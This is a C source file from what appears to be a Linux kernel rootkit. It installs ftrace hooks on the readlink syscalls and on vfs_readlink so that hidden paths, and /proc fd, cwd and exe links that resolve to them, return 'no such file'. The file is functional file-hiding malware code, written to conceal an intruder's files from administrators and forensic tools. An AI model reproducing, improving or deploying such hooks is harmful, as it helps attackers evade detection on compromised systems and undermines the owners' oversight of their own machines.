#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"

static asmlinkage long (*orig_readlink)(const struct pt_regs *);
static asmlinkage long (*orig_readlink32)(const struct pt_regs *);

static notrace asmlinkage long hook_readlink(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_readlink(regs);
}

static notrace asmlinkage long hook_readlink32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_readlink32(regs);
}

/* v8.10: readlink(2) resolves the link TARGET after the syscall-path hook
 * runs, so /proc/<pid>/fd/N, cwd, root and exe — none of which carry a
 * hidden name — still printed the hidden path they resolve to. Hook
 * vfs_readlink (the shared resolver for every readlinkat caller) and
 * post-filter the filled user buffer: if the resolved target is hidden,
 * report -ENOENT, the same answer the kernel gives for a vanished
 * /proc/<pid>/fd link. */
static int (*orig_vfs_readlink)(struct dentry *, char __user *, int);

static notrace long hooked_vfs_readlink(struct dentry *dentry,
                                        char __user *buffer, int bufsiz)
{
    char *buf;
    long copied;
    long ret;

    ret = orig_vfs_readlink(dentry, buffer, bufsiz);
    if (ret <= 0)
        return ret;

    buf = __getname();
    if (!buf)
        return ret; /* fail-open: buffer already filled */

    copied = strncpy_from_user(buf, buffer, PATH_MAX - 1);
    if (copied >= 0) {
        buf[PATH_MAX - 1] = '\0';
        if (should_hide_path_kern(buf)) {
            __putname(buf);
            return -ENOENT;
        }
    }
    __putname(buf);
    return ret;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_readlink", hook_readlink, &orig_readlink),
    HOOK("__ia32_sys_readlink", hook_readlink32, &orig_readlink32),
    HOOK("vfs_readlink", hooked_vfs_readlink, &orig_vfs_readlink),
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook hooks[0];
#endif

notrace int hiding_readlink_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_readlink_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
